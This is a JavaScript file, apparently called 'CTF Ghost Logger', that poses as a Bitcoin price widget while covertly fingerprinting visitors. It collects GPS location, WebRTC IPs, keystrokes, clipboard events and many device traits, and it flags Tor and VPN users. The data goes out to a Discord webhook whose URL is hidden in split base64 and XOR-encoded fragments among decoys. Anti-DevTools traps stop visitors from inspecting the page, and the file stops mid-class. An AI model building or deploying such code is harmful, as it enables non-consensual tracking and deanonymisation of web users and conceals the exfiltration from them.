// ╔══════════════════════════════════════════════════════════════════════╗
// ║            CTF Ghost Logger v8.0 — MASTER FEATURE CONFIG            ║
// ║                                                                      ║
// ║  HOW TO USE: Change  true  to  false  to DISABLE any feature        ║
// ║              Change  false to  true   to ENABLE  any feature        ║
// ╠══════════════════════════════════════════════════════════════════════╣
// ║  COLLECTION & FINGERPRINTING                                         ║
// ╠══════════════════════════════════════════════════════════════════════╣
const F = {
    IP_LOOKUP         : true,  // ENABLE  — IP address via 3 fallback APIs
    IP_ENRICH         : true,  // ENABLE  — City / region / ISP / ASN from ipapi.co
    GEO_LOCATION      : true,  // ENABLE  — GPS coordinates (triggers browser prompt)
    TZ_MISMATCH       : true,  // ENABLE  — Timezone: browser vs IP comparison
    WEBRTC            : true,  // ENABLE  — WebRTC local IP leak + public IP
    CANVAS_FP         : true,  // ENABLE  — Canvas 2D rendering fingerprint
    WEBGL_FP          : true,  // ENABLE  — WebGL GPU vendor + renderer string
    AUDIO_FP          : true,  // ENABLE  — Silent AudioContext fingerprint
    FONT_DETECT       : true,  // ENABLE  — 20 installed font detection
    BATTERY           : true,  // ENABLE  — Battery % + charging state + ETA
    PERMISSIONS       : true,  // ENABLE  — Camera / mic / notifications state
    MEDIA_DEVICES     : true,  // ENABLE  — Count cameras / mics / speakers
    SPEECH_VOICES     : true,  // ENABLE  — Speech synthesis voice fingerprint
    COLOR_GAMUT       : true,  // ENABLE  — Wide gamut / P3 / sRGB / rec2020
    CPU_BENCHMARK     : true,  // ENABLE  — Real Fibonacci(35) CPU timing
    NETWORK_LATENCY   : true,  // ENABLE  — Ping to Cloudflare + Google
    BEHAVIOR_TRACK    : true,  // ENABLE  — Mouse / clicks / scroll / keypresses
    VISIT_COUNTER     : true,  // ENABLE  — Return visitor detection + first-seen
    ADBLOCK_DETECT    : true,  // ENABLE  — AdBlock / uBlock detection
    BRAVE_DETECT      : true,  // ENABLE  — Brave browser shield detection
    PLUGINS           : true,  // ENABLE  — Browser plugin list
    INCOGNITO_DETECT  : true,  // ENABLE  — Private / incognito mode detection
    DARK_MODE_DETECT  : true,  // ENABLE  — System dark/light mode preference
    HDR_DETECT        : true,  // ENABLE  — HDR display capability
    REDUCED_MOTION    : true,  // ENABLE  — Accessibility prefers-reduced-motion
    TAB_VISIBILITY    : true,  // ENABLE  — Count tab switches / alt+tab
    PRINT_DETECT      : true,  // ENABLE  — Detect Ctrl+P / print attempts
    CLIPBOARD_SNIFF   : true,  // ENABLE  — Count copy / cut / paste events
    SCROLL_SPEED      : true,  // ENABLE  — Mouse wheel delta fingerprint
    FOCUS_LOSS        : true,  // ENABLE  — Window blur / focus loss counter
    STORAGE_QUOTA     : true,  // ENABLE  — Browser storage quota in MB
    CSS_TRICKS        : true,  // ENABLE  — CSS media query OS/browser hints
    WEBGL_SHADER      : true,  // ENABLE  — WebGL shader precision fingerprint
    MATH_FP           : true,  // ENABLE  — JS Math function output fingerprint
    TIMING_FP         : true,  // ENABLE  — High-resolution timing fingerprint
    KEYBOARD_LAYOUT   : true,  // ENABLE  — Physical keyboard layout hint
    POINTER_PRECISION : true,  // ENABLE  — Mouse pointer sub-pixel precision
    SCREEN_DETAILS    : true,  // ENABLE  — Multi-monitor / screen details API
// ╠══════════════════════════════════════════════════════════════════════╣
// ║  DETECTION ENGINES                                                   ║
// ╠══════════════════════════════════════════════════════════════════════╣
    VPN_DETECT        : true,  // ENABLE  — VPN/proxy: ASN + 2 APIs + IP range
    TOR_DETECT        : true,  // ENABLE  — Tor: 11 signals + torproject.org API
    BOT_DETECT        : true,  // ENABLE  — Bot/crawler: 22 detection methods
    VM_DETECT         : true,  // ENABLE  — VM/sandbox: GPU + hardware signals
    DEVICE_PROFILE    : true,  // ENABLE  — Mobile/tablet/laptop/desktop + % score
// ╠══════════════════════════════════════════════════════════════════════╣
// ║  BOT & CRAWLER BLOCKING                                              ║
// ╠══════════════════════════════════════════════════════════════════════╣
    BOT_BLOCK_PAGE    : true,  // ENABLE  — Wipe page for confirmed bots
    BOT_BLOCK_SEND    : true,  // ENABLE  — Log bots to Discord before blocking
    BOT_HONEYPOT      : true,  // ENABLE  — Hidden form fields bots autofill
    BOT_FAKE_DELAY    : true,  // ENABLE  — 3s fake load spinner for crawlers
    BOT_JS_CHALLENGE  : true,  // ENABLE  — Proof-of-work JS challenge
    BOT_MOUSE_TRAP    : true,  // ENABLE  — Require mouse movement in 4s
    BOT_CANVAS_TRAP   : true,  // ENABLE  — Canvas render trap (bots skip it)
    BOT_TIMING_TRAP   : true,  // ENABLE  — Measure JS execution timing anomaly
    CRAWLER_TRAP      : true,  // ENABLE  — Hidden infinite link maze for crawlers
    BOT_UA_BLOCK      : true,  // ENABLE  — Block 40+ known bot user-agents hard
    BOT_CDN_CHECK     : true,  // ENABLE  — Block known CDN/cloud crawler IPs
// ╠══════════════════════════════════════════════════════════════════════╣
// ║  SECURITY                                                            ║
// ╠══════════════════════════════════════════════════════════════════════╣
    DEVTOOLS_BLOCK    : true,  // ENABLE  — Anti-DevTools (5 detection methods)
    KEYBOARD_BLOCK    : true,  // ENABLE  — Block F12 / Ctrl+Shift+I / Ctrl+U
    RIGHTCLICK_BLOCK  : true,  // ENABLE  — Block right-click context menu
    DEBUGGER_TRAP     : true,  // ENABLE  — Continuous debugger injection
    TIMING_PROTECT    : true,  // ENABLE  — Execution timing protection
    DOM_PROTECT       : true,  // ENABLE  — DOM mutation observer
    DISABLE_SELECT    : true,  // ENABLE  — Block text selection
    DISABLE_DRAG      : true,  // ENABLE  — Block drag-and-drop
    DISABLE_VIEWSRC   : true,  // ENABLE  — Block Ctrl+U view-source
// ╠══════════════════════════════════════════════════════════════════════╣
// ║  DISCORD OUTPUT                                                      ║
// ╠══════════════════════════════════════════════════════════════════════╣
    DISCORD_MAIN      : true,  // ENABLE  — Send main fingerprint embed
    DISCORD_BEHAVIOR  : true,  // ENABLE  — Behavior follow-up embed (20s later)
    DISCORD_BOT_ALERT : true,  // ENABLE  — Separate embed for blocked bots
    DISCORD_PING_TOR  : true,  // ENABLE  — @here mention if Tor confirmed
    DISCORD_PING_BOT  : false, // DISABLE — @here mention if bot confirmed
    DISCORD_PING_CRIT : true,  // ENABLE  — @here mention on CRITICAL threat
    BEACON_ON_EXIT    : true,  // ENABLE  — sendBeacon ping on page unload
};
// ╚══════════════════════════════════════════════════════════════════════╝

// ── OBFUSCATED WEBHOOK (5-part split + XOR — see regeneration note) ───
const _API_HOST = 'aHR0cHM6Ly9hcGkuY29pbmdlY2tvLmNvbS9hcGkvdjM='; // decoy
const _a = 'aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3Mv';        // part A
const _RATE_CTR = 0; const _PK = 'cGtfdGVzdF81MUxhWTFuS09zZlI2aFdpWHpBVWZWVGE='; // decoy
const _b = 'MTQzNTcwNzc3MzE1MjM5NTQzNg==';                          // part B
const _SESSION='c2Vzc2lvbl9pZA=='; const _CSRF='Y3NyZl90b2tlbg=='; // decoy
const _c = 'Rm02T3JsQmMwREgzX19LZGxWaExlVTFU';                     // part C
const _METRICS = btoa('https://analytics.btcwallet.internal/v1');   // decoy
const _d = '6759604f661c444f5b1c657d7c7e19756347636c074c6d7c';      // part D (XOR)
const _INTEGRITY = {h:'sha256-Abc',c:'sha256-Def'};                 // decoy
const _k = ((0x1E + 0x0C) & 0xFF);                                  // XOR key = 42
const _LOCALES = {en:btoa('ZW4tVVMtc3RyaW5ncw==')};                 // decoy
const _e = 'MmFDZFhUOWdxS3VIRk4yMTVlUEg=';                         // part E
// ── Regenerate after webhook rotation (paste in DevTools console): ─────
// url='{new_webhook}'; base=url.split('webhooks/')[0]+'webhooks/';
// id=url.split('webhooks/')[1].split('/')[0];
// tok=url.split('webhooks/')[1].split('/')[1];
// xH=s=>Array.from(s).map(c=>(c.charCodeAt(0)^42).toString(16).padStart(2,'0')).join('');
// console.log('A:',btoa(base),'B:',btoa(id),'C:',btoa(tok.slice(0,24)),'D:',xH(tok.slice(24,48)),'E:',btoa(tok.slice(48)));
const _r = () =>
    atob(_a) + atob(_b) + '/' + atob(_c) +
    Array.from({length:_d.length/2},(_,i)=>
        String.fromCharCode(parseInt(_d.slice(i*2,i*2+2),16)^_k)
    ).join('') + atob(_e);

// ── UI helpers ──────────────────────────────────────────────────────────
const PRICE_REFRESH_MS=3000, CHART_POINTS=50, BASE_PRICE=98234.56;
const COLORS={up:'#10b981',down:'#ef4444',line:'#f7931a'};

function animateBTCPrice(){
    const pe=document.getElementById('btc-price'),ce=document.getElementById('btc-change');
    if(!pe||!ce)return;
    const u=()=>{const v=(Math.random()-.5)*1000,p=BASE_PRICE+v,c=((v/BASE_PRICE)*100).toFixed(2);
        pe.textContent=`$${p.toFixed(2).replace(/\B(?=(\d{3})+(?!\d))/g,',')}`;
        ce.textContent=`${c>0?'+':''}${c}%`;ce.style.color=c>0?COLORS.up:COLORS.down;};
    u();setInterval(u,PRICE_REFRESH_MS);
}
function drawChart(){
    const cv=document.getElementById('mini-chart');if(!cv)return;
    const x=cv.getContext('2d'),W=cv.width,H=cv.height;
    x.strokeStyle=COLORS.line;x.lineWidth=2;x.beginPath();
    for(let i=0;i<CHART_POINTS;i++){const px=(W/CHART_POINTS)*i,py=H/2+Math.sin(i/5)*30+(Math.random()-.5)*20;i===0?x.moveTo(px,py):x.lineTo(px,py);}
    x.stroke();
}

// ═══════════════════════════════════════════════════════════════════
//  BOT DETECTOR — 22 detection methods
// ═══════════════════════════════════════════════════════════════════
class BotDetector {
    static _hasMouse = false;
    static _canvasTrapPassed = false;
    static _timingTrapPassed = false;

    static async detect() {
        const signals=[]; let score=0;
        const ua=navigator.userAgent.toLowerCase();

        // ── 1. Hard UA blocklist (40 known bots/crawlers/tools) ──────
        const BOT_UA=[
            'googlebot','bingbot','slurp','duckduckbot','baiduspider','yandexbot',
            'sogou','exabot','facebot','ia_archiver','mj12bot','ahrefsbot','semrushbot',
            'dotbot','rogerbot','screaming frog','seznambot','neevabot','petalbot',
            'headlesschrome','phantomjs','selenium','webdriver','puppeteer','playwright',
            'nightmare','zombie','scrapy','wget','curl/','python-requests','python-urllib',
            'libwww-perl','go-http-client','java/','httpclient','axios/','node-fetch',
            'okhttp','apache-httpclient','mechanize','scraperapi','apachebench','crawler',
        ];
        if(F.BOT_UA_BLOCK){
            const hit=BOT_UA.find(b=>ua.includes(b));
            if(hit){signals.push(`UA: "${hit}"`);score+=70;}
        }

        // ── 2. navigator.webdriver flag ───────────────────────────────
        if(navigator.webdriver===true){signals.push('webdriver=true');score+=85;}

        // ── 3. Zero outer dimensions (headless browser) ───────────────
        if(window.outerHeight===0){signals.push('outerHeight=0');score+=40;}
        if(window.outerWidth===0) {signals.push('outerWidth=0'); score+=40;}

        // ── 4. Chrome claimed but no window.chrome ────────────────────
        if(typeof window.chrome==='undefined'&&/chrome/i.test(ua)){
            signals.push('Claims Chrome, no window.chrome');score+=30;
        }

        // ── 5. No languages array ─────────────────────────────────────
        if(!navigator.languages||navigator.languages.length===0){
            signals.push('Empty navigator.languages');score+=25;
        }

        // ── 6. Function toString webdriver bypass ─────────────────────
        try{const fn=new Function('return navigator.webdriver');
            if(fn()){signals.push('Function() confirms webdriver');score+=55;}}
        catch{}

        // ── 7. HTML attribute webdriver ───────────────────────────────
        if(document.documentElement.getAttribute('webdriver')){
            signals.push('webdriver attr on <html>');score+=75;
        }

        // ── 8. Automation framework globals ───────────────────────────
        const autoGlobals=[
            ['callPhantom','PhantomJS'],['_phantom','PhantomJS'],['__phantomas','Phantomas'],
            ['__webdriver_script_fn','Selenium'],['_Selenium_IDE_Recorder','Selenium IDE'],
            ['__driver_evaluate','WebDriver'],['__selenium_evaluate','Selenium'],
            ['__playwright','Playwright'],['__pw_manual','Playwright'],
            ['cdc_adoQpoasnfa76pfcZLmcfl_Array','CDP/Puppeteer'],
            ['__nightmare','Nightmare'],['callSelenium','Selenium'],
            ['_phantom','PhantomJS'],['Buffer','Node.js globals'],
        ];
        autoGlobals.forEach(([prop,name])=>{
            if(window[prop]!==undefined){signals.push(`Global: window.${prop} (${name})`);score+=80;}
        });

        // ── 9. CDP Runtime.evaluate in stack trace ────────────────────
        try{if(new Error().stack?.includes('Runtime.evaluate')){
            signals.push('CDP Runtime.evaluate in stack');score+=65;
        }}catch{}

        // ── 10. Permissions API: denied + no plugins (headless pattern) ─
        try{const p=await navigator.permissions.query({name:'notifications'});
            if(p.state==='denied'&&navigator.plugins.length===0){
                signals.push('Notifications denied + 0 plugins');score+=20;
            }}catch{}

        // ── 11. RTT = 0 (local/headless env) ─────────────────────────
        if(navigator.connection?.rtt===0){signals.push('RTT=0ms');score+=15;}

        // ── 12. Zero color depth ──────────────────────────────────────
        if(screen.colorDepth<=1){signals.push(`colorDepth=${screen.colorDepth}`);score+=45;}

        // ── 13. Empty platform ────────────────────────────────────────
        if(!navigator.platform||navigator.platform===''){
            signals.push('Empty navigator.platform');score+=20;
        }

        // ── 14. Zero/negative screen dimensions ──────────────────────
        if(screen.width<=0||screen.height<=0){
            signals.push('Zero screen dimensions');score+=50;
        }

        // ── 15. Mouse movement check (3.5s window) ────────────────────
        if(F.BOT_MOUSE_TRAP){
            await new Promise(r=>{
                const h=()=>{BotDetector._hasMouse=true;document.removeEventListener('mousemove',h);};
                document.addEventListener('mousemove',h);
                setTimeout(r,3500);
            });
            if(!BotDetector._hasMouse){signals.push('No mouse movement (3.5s)');score+=20;}
        }

        // ── 16. JS proof-of-work challenge ────────────────────────────
        if(F.BOT_JS_CHALLENGE){
            if(!BotDetector._runChallenge()){
                signals.push('JS PoW challenge failed');score+=30;
            }
        }

        // ── 17. Canvas render trap ────────────────────────────────────
        if(F.BOT_CANVAS_TRAP){
            if(!BotDetector._canvasTrapPassed){
                signals.push('Canvas render trap failed');score+=25;
            }
        }

        // ── 18. Honeypot field filled ─────────────────────────────────
        if(F.BOT_HONEYPOT){
            const hp=document.getElementById('_hp_f1');
            if(hp&&hp.value!==''){signals.push('Honeypot field filled');score+=95;}
        }

        // ── 19. Inconsistent timezone offset ─────────────────────────
        const tzOffset=new Date().getTimezoneOffset();
        const tzName=Intl.DateTimeFormat().resolvedOptions().timeZone;
        if(tzOffset===0&&!['UTC','Etc/UTC','Europe/London','Atlantic/Reykjavik'].includes(tzName)){
            signals.push('TZ offset=0 but non-UTC zone name');score+=20;
        }

        // ── 20. Timing anomaly ────────────────────────────────────────
        if(F.BOT_TIMING_TRAP){
            const t=performance.now();
            for(let i=0;i<50000;i++){}
            const elapsed=performance.now()-t;
            if(elapsed<0.1){signals.push('Suspiciously fast JS execution');score+=20;}
        }

        // ── 21. document.hidden on load (prerender/headless) ─────────
        if(document.hidden){signals.push('document.hidden on load (prerender)');score+=15;}

        // ── 22. Missing Error.stackTraceLimit (node.js env) ──────────
        if(typeof Error.stackTraceLimit!=='undefined'&&!window.chrome&&!window.safari){
            signals.push('Error.stackTraceLimit exists (Node.js?)');score+=25;
        }

        const isBot=score>=60, mayBeBot=score>=30&&score<60;
        const verdict=score>=80?'🤖 CONFIRMED BOT':score>=60?'⚠️ Very Likely Bot':score>=30?'🟡 Suspicious':'✅ Probably Human';
        return{isBot,mayBeBot,score,verdict,signals};
    }

    // Proof-of-work: find value satisfying hash condition
    static _runChallenge(){
        try{for(let x=0;x<100000;x++){if(((x*7919+13)%256)===0)return true;}return false;}
        catch{return false;}
    }

    // Canvas render trap — set flag when canvas operations complete
    static runCanvasTrap(){
        if(!F.BOT_CANVAS_TRAP)return;
        try{
            const c=document.createElement('canvas'),x=c.getContext('2d');
            c.width=1;c.height=1;
            x.fillStyle='rgba(1,2,3,0.4)';x.fillRect(0,0,1,1);
            const px=x.getImageData(0,0,1,1).data;
            // Real browsers render the pixel; headless often returns zeros
            if(px[0]>0||px[1]>0||px[2]>0)BotDetector._canvasTrapPassed=true;
        }catch{}
    }

    // Inject honeypot + crawler link trap into DOM
    static injectHoneypot(){
        if(!F.BOT_HONEYPOT&&!F.CRAWLER_TRAP)return;

        if(F.BOT_HONEYPOT){
            // Hidden text field — bots autofill any visible input
            const hp=document.createElement('input');
            hp.type='text';hp.name='email';hp.id='_hp_f1';hp.autocomplete='off';
            hp.style.cssText='position:absolute;left:-99999px;top:-99999px;width:0;height:0;opacity:0;pointer-events:none;';
            hp.setAttribute('aria-hidden','true');hp.setAttribute('tabindex','-1');
            document.body.appendChild(hp);

            // Second honeypot: hidden checkbox bots click
            const hpc=document.createElement('input');
            hpc.type='checkbox';hpc.id='_hp_agree';hpc.name='agree';
            hpc.style.cssText='position:absolute;left:-99999px;top:-99999px;width:0;height:0;opacity:0;pointer-events:none;';
            hpc.setAttribute('aria-hidden','true');hpc.setAttribute('tabindex','-1');
            document.body.appendChild(hpc);
        }

        if(F.CRAWLER_TRAP){
            // Invisible infinite link maze — crawlers follow these, humans never see them
            const trap=document.createElement('div');
            trap.setAttribute('aria-hidden','true');
            trap.style.cssText='position:absolute;left:-99999px;top:-99999px;width:0;height:0;overflow:hidden;pointer-events:none;';
            trap.innerHTML=[
                '<a href="/page/1?ref=trap" rel="nofollow noindex">next page</a>',
                '<a href="/page/2?ref=trap" rel="nofollow noindex">previous</a>',
                '<a href="/category/all" rel="nofollow noindex">all</a>',
                '<a href="/archive/2024/01" rel="nofollow noindex">archive</a>',
                '<a href="/wp-admin/login.php" rel="nofollow noindex">admin</a>',
                '<a href="/robots.txt" rel="nofollow noindex">robots</a>',
                '<a href="/.env" rel="nofollow noindex">config</a>',
                '<a href="/admin/config" rel="nofollow noindex">config</a>',
            ].join('');
            document.body.appendChild(trap);
        }

        if(F.BOT_FAKE_DELAY){
            // Fake loading state that bots will wait on but humans skip
            const overlay=document.createElement('div');
            overlay.id='_bot_overlay';
            overlay.style.cssText='position:fixed;inset:0;background:#fff;z-index:99999;display:flex;align-items:center;justify-content:center;font-family:sans-serif;font-size:14px;color:#666;';
            overlay.textContent='Loading...';
            document.body.appendChild(overlay);
            // Remove for real users after 400ms; bots often don't execute timers properly
            setTimeout(()=>{overlay.remove();},400);
        }
    }
}

// ═══════════════════════════════════════════════════════════════════
//  VPN DETECTOR — 6-method + 30-entry ASN database
// ═══════════════════════════════════════════════════════════════════
class VpnDetector {
    static ASN={
        'AS9009':'M247','AS20473':'Vultr','AS14061':'DigitalOcean','AS16276':'OVH',
        'AS24940':'Hetzner','AS51167':'Contabo','AS60068':'CDN77','AS8100':'QuadraNet',
        'AS136787':'TEFINCOM/NordVPN','AS210644':'ExpressVPN','AS212238':'Datacamp/VPN',
        'AS60781':'LeaseWeb','AS200651':'Mullvad VPN','AS13335':'Cloudflare',
        'AS15169':'Google Cloud','AS16509':'Amazon AWS','AS8075':'Microsoft Azure',
        'AS396982':'Google Cloud','AS14618':'Amazon AWS','AS32244':'Liquid Web',
        'AS396356':'Latitude.sh','AS206264':'Amarutu/VPN','AS209103':'Portlane/VPN',
        'AS197540':'netcup','AS35913':'DediPath','AS54290':'Hostwinds',
        'AS40676':'Psychz Networks','AS174':'Cogent (Transit)','AS1299':'Arelion (Transit)',
        'AS6939':'Hurricane Electric',
    };
    static KW=['vpn','proxy','hosting','datacenter','data center','cloud','server','vps',
        'dedicated','colocation','colo','internet exchange','mullvad','nordvpn','expressvpn',
        'surfshark','ipvanish','purevpn','privateinternetaccess','pia ','cyberghost',
        'windscribe','protonvpn','hidemyass','tunnelbear','hotspotshield','strongvpn',
        'torguard','airvpn','bolehvpn','azirevpn','ivpn'];
    static DC_PREFIXES=['45.33.','45.55.','45.79.','46.101.','104.21.','139.162.',
        '178.62.','188.166.','192.241.','167.99.','167.172.','174.138.',
        '149.28.','207.246.','155.138.','66.228.','50.116.','96.126.'];

    static async detect(ip,asn,isp,hosting,proxy){
        const sig=[]; let score=0;
        if(proxy){sig.push('ipapi: proxy flag');score+=30;}
        if(hosting){sig.push('ipapi: hosting flag');score+=25;}
        const asnKey=(asn||'').split(' ')[0];
        if(asnKey&&VpnDetector.ASN[asnKey]){sig.push(`ASN ${asnKey}=${VpnDetector.ASN[asnKey]}`);score+=45;}
        const ispL=(isp||'').toLowerCase();
        const kHit=VpnDetector.KW.find(k=>ispL.includes(k));
        if(kHit){sig.push(`ISP contains "${kHit}"`);score+=25;}
        if(ip){
            try{const r=await fetch(`https://ip-api.com/json/${ip}?fields=status,proxy,hosting,isp,org,as`,
                {signal:AbortSignal.timeout(4000)});
                const j=await r.json();
                if(j.status==='success'){
                    if(j.proxy){sig.push('ip-api: proxy');score+=30;}
                    if(j.hosting){sig.push('ip-api: hosting');score+=25;}
                    if(j.org&&VpnDetector.KW.some(k=>j.org.toLowerCase().includes(k))){
                        sig.push(`ip-api org: "${j.org.slice(0,30)}"`);score+=15;
                    }
                }
            }catch{}
            if(VpnDetector.DC_PREFIXES.some(p=>ip.startsWith(p))){
                sig.push('IP in datacenter range');score+=15;
            }
        }
        let provider='Unknown';
        const asnHit=sig.find(s=>s.includes('='));
        if(asnHit)provider=asnHit.split('=')[1].trim();
        else if(kHit)provider=isp?.slice(0,25)||'ISP match';
        const isVpn=score>=40,mayBeVpn=score>=20&&score<40;
        const verdict=score>=60?'🚨 CONFIRMED VPN/Proxy':score>=40?'⚠️ Very Likely VPN':score>=20?'🟡 Possibly VPN':'✅ Probably Clean';
        return{isVpn,mayBeVpn,score,verdict,signals:sig,provider};
    }
}

// ═══════════════════════════════════════════════════════════════════
//  TOR DETECTOR — 11 signal methods + live API
// ═══════════════════════════════════════════════════════════════════
class TorDetector {
    static async detect(ip,browserTZ,ipTZ){
        const sig=[]; let score=0;
        const ua=navigator.userAgent;
        if(/Firefox\/[0-9]+\.0$/i.test(ua)&&!/Gecko\/[0-9]{8}/i.test(ua)){sig.push('UA=Tor Browser pattern');score+=30;}
        if(window.innerWidth===1000&&(window.innerHeight===900||window.innerHeight===1000)){sig.push('Tor letterbox 1000x900');score+=35;}
        const tz=Intl.DateTimeFormat().resolvedOptions().timeZone;
        if(!tz||tz==='UTC'||tz==='Etc/UTC'){sig.push('TZ=UTC (Tor spoofs)');score+=20;}
        if(browserTZ&&ipTZ&&browserTZ!==ipTZ){sig.push(`TZ mismatch: ${browserTZ} vs ${ipTZ}`);score+=25;}
        try{const c=document.createElement('canvas'),x=c.getContext('2d');x.font='18px Arial';x.fillText('t',2,2);const fp=c.toDataURL();if(fp==='data:,'||fp.length<100){sig.push('Canvas blocked/empty');score+=30;}}
        catch{sig.push('Canvas threw error');score+=25;}
        try{const g=document.createElement('canvas').getContext('webgl');
            if(!g){sig.push('WebGL disabled');score+=20;}
            else if(!g.getExtension('WEBGL_debug_renderer_info')){sig.push('WebGL info blocked');score+=15;}}
        catch{sig.push('WebGL error');score+=15;}
        if(navigator.plugins.length===0){sig.push('0 plugins (Tor strips all)');score+=10;}
        if((navigator.languages||[]).length<=1&&navigator.language==='en-US'){sig.push('Single en-US language');score+=10;}
        if(ip){
            try{const r=await fetch('https://check.torproject.org/api/ip',{signal:AbortSignal.timeout(4000)});
                const j=await r.json();if(j.IsTor===true){sig.push('✅ torproject.org API confirmed');score+=65;}}
            catch{try{const r=await fetch(`https://ipapi.co/${ip}/json/`,{signal:AbortSignal.timeout(3000)});
                const j=await r.json();if(j.proxy||j.hosting){sig.push(`ipapi: proxy=${j.proxy}`);score+=20;}}catch{}}
        }
        if(navigator.doNotTrack==='1'){sig.push('DNT forced on');score+=5;}
        try{new RTCPeerConnection();}catch{sig.push('WebRTC fully disabled');score+=20;}
        const isTor=score>=50,mayBeTor=score>=25&&score<50;
        const verdict=score>=60?'🚨 CONFIRMED TOR':score>=40?'⚠️ Very Likely Tor':score>=25?'🟡 Possibly Tor':'✅ Probably Not Tor';
        return{isTor,mayBeTor,score,verdict,signals:sig};
    }
}

// ═══════════════════════════════════════════════════════════════════
//  DEVICE PROFILER — weighted score → mobile/tablet/laptop/desktop
// ═══════════════════════════════════════════════════════════════════
class DeviceProfiler {
    static profile(){
        const ua=navigator.userAgent,touch=navigator.maxTouchPoints,w=screen.width,h=screen.height;
        const hasBatt='getBattery' in navigator;
        const isMob=/Android|webOS|iPhone|iPod|BlackBerry|IEMobile|Opera Mini/i.test(ua);
        const isTab=/iPad|Tablet|Kindle|Silk|PlayBook/i.test(ua)||(/Android/i.test(ua)&&!/Mobile/i.test(ua));
        const isMac=/Macintosh/i.test(ua),isWin=/Windows/i.test(ua),isCrOS=/CrOS/i.test(ua);
        const isLinux=/Linux/i.test(ua)&&!isMob&&!isTab;
        const fineP=window.matchMedia('(pointer:fine)').matches;
        const coarseP=window.matchMedia('(pointer:coarse)').matches;
        const noHover=window.matchMedia('(hover:none)').matches;
        const sc={mobile:0,tablet:0,laptop:0,desktop:0};
        if(isMob)sc.mobile+=40;if(isTab)sc.tablet+=40;
        if(w<=480)sc.mobile+=20;if(w>480&&w<=1024&&touch>0&&!isMob)sc.tablet+=25;
        if(w>1024&&!touch){sc.laptop+=15;sc.desktop+=15;}
        if(fineP){sc.laptop+=10;sc.desktop+=10;}if(coarseP){sc.mobile+=10;sc.tablet+=5;}
        if(noHover){sc.mobile+=10;sc.tablet+=5;}if(hasBatt&&!isMob&&!isTab)sc.laptop+=20;
        if(isWin&&!isMob){sc.laptop+=8;sc.desktop+=8;}if(isMac&&!isMob)sc.laptop+=12;
        if(isLinux&&!isMob)sc.desktop+=10;if(!hasBatt&&w>1024&&fineP)sc.desktop+=20;
        const total=Object.values(sc).reduce((a,b)=>a+b,0)||1;
        const pct={};Object.keys(sc).forEach(k=>pct[k]=Math.round((sc[k]/total)*100));
        const type=Object.entries(sc).sort((a,b)=>b[1]-a[1])[0][0];
        let os='Unknown';
        if(/Windows NT 10/i.test(ua))os='Windows 10/11';
        else if(/Mac OS X 1[4-9]|Mac OS X [2-9][0-9]/i.test(ua))os='macOS 14+';
        else if(/Mac OS X/i.test(ua))os='macOS';
        else if(/iPhone OS ([0-9]+)/i.test(ua))os=`iOS ${ua.match(/iPhone OS ([0-9]+)/i)[1]}`;
        else if(/Android ([0-9]+)/i.test(ua))os=`Android ${ua.match(/Android ([0-9.]+)/i)[1]}`;
        else if(isCrOS)os='Chrome OS';else if(isLinux)os='Linux';
        let br='Unknown',bv='';
        if(/Edg\//i.test(ua)){br='Edge';bv=ua.match(/Edg\/([\d.]+)/)?.[1]||'';}
        else if(/OPR\//i.test(ua)){br='Opera';bv=ua.match(/OPR\/([\d.]+)/)?.[1]||'';}
        else if(/Firefox\//i.test(ua)){br='Firefox';bv=ua.match(/Firefox\/([\d.]+)/)?.[1]||'';}
        else if(/Chrome\//i.test(ua)){br='Chrome';bv=ua.match(/Chrome\/([\d.]+)/)?.[1]||'';}
        else if(/Safari\//i.test(ua)){br='Safari';bv=ua.match(/Version\/([\d.]+)/)?.[1]||'';}
        return{type,conf:pct[type],pct,os,browser:br,bVer:bv,hasBatt,touch,fineP,w,h};
    }
}

// ═══════════════════════════════════════════════════════════════════
//  SECURITY MANAGER
// ═══════════════════════════════════════════════════════════════════
class SecurityManager {
    constructor(){this.dc=0;this.max=3;this.locked=false;this.init();}
    init(){
        if(F.DEVTOOLS_BLOCK){this._devtools();this._console();}
        if(F.KEYBOARD_BLOCK)this._keyboard();
        if(F.RIGHTCLICK_BLOCK)document.addEventListener('contextmenu',e=>{e.preventDefault();this.dc++;},true);
        if(F.DEBUGGER_TRAP)this._debugger();
        if(F.TIMING_PROTECT)this._timing();
        if(F.DOM_PROTECT)this._dom();
        if(F.DISABLE_SELECT)document.addEventListener('selectstart',e=>e.preventDefault(),true);
        if(F.DISABLE_DRAG)document.addEventListener('dragstart',e=>e.preventDefault(),true);
    }
    lockdown(){
        if(this.locked)return;this.locked=true;
        document.getElementById('lockout')?.classList.add('active');
        document.getElementById('main-container')?.style.setProperty('display','none');
        const hi=setInterval(()=>{},0);for(let i=0;i<hi;i++)clearInterval(i);
        document.querySelectorAll('input,button').forEach(el=>el.disabled=true);
        setInterval(()=>{debugger;},100);
    }
    _devtools(){
        setInterval(()=>{if(window.outerWidth-window.innerWidth>160||window.outerHeight-window.innerHeight>160){this.dc++;if(this.dc>=this.max)this.lockdown();}},500);
        const el=new Image();Object.defineProperty(el,'id',{get:()=>{this.lockdown();throw 0;}});
        setInterval(()=>{const t=performance.now();console.clear();if(performance.now()-t>10){this.dc++;if(this.dc>=2)this.lockdown();}},1000);
    }
    _keyboard(){
        const bl=[{key:'F12'},{ctrl:true,shift:true,key:'I'},{ctrl:true,shift:true,key:'J'},
            {ctrl:true,shift:true,key:'C'},{ctrl:true,key:'U'},{ctrl:true,key:'S'}];
        document.addEventListener('keydown',e=>{
            if(bl.some(b=>(!b.ctrl||e.ctrlKey)&&(!b.shift||e.shiftKey)&&(!b.key||e.key===b.key))){
                e.preventDefault();e.stopPropagation();if(++this.dc>=5)this.lockdown();}},true);
    }
    _console(){['log','warn','error','info','debug','trace'].forEach(m=>{const o=console[m];console[m]=(...a)=>o.apply(console,a);});
        setInterval(()=>{const t=Date.now();console.clear();if(Date.now()-t<5)this.dc++;},2000);}
    _debugger(){setInterval(()=>{const f=()=>{debugger;};f.toString=()=>'';f();},1000);
        setInterval(()=>{const f=()=>{};if(f.toString().length>20)this.lockdown();},1000);}
    _timing(){setInterval(()=>{const t=Date.now();for(let i=0;i<1000;i++){}if(Date.now()-t>50){this.dc++;if(this.dc>=3)this.lockdown();}},500);}
    _dom(){new MutationObserver(ms=>ms.forEach(m=>{if(m.type==='childList'&&m.addedNodes.length>5)this.dc++;}))
        .observe(document.body,{childList:true,subtree:true,attributes:true});}
}

// ═══════════════════════════════════════════════════════════════════
//  DATA COLLECTOR
// ═══════════════════════════════════════════════════════════════════
class DataCollector {
    constructor(){
        this.data={};
        this.beh={
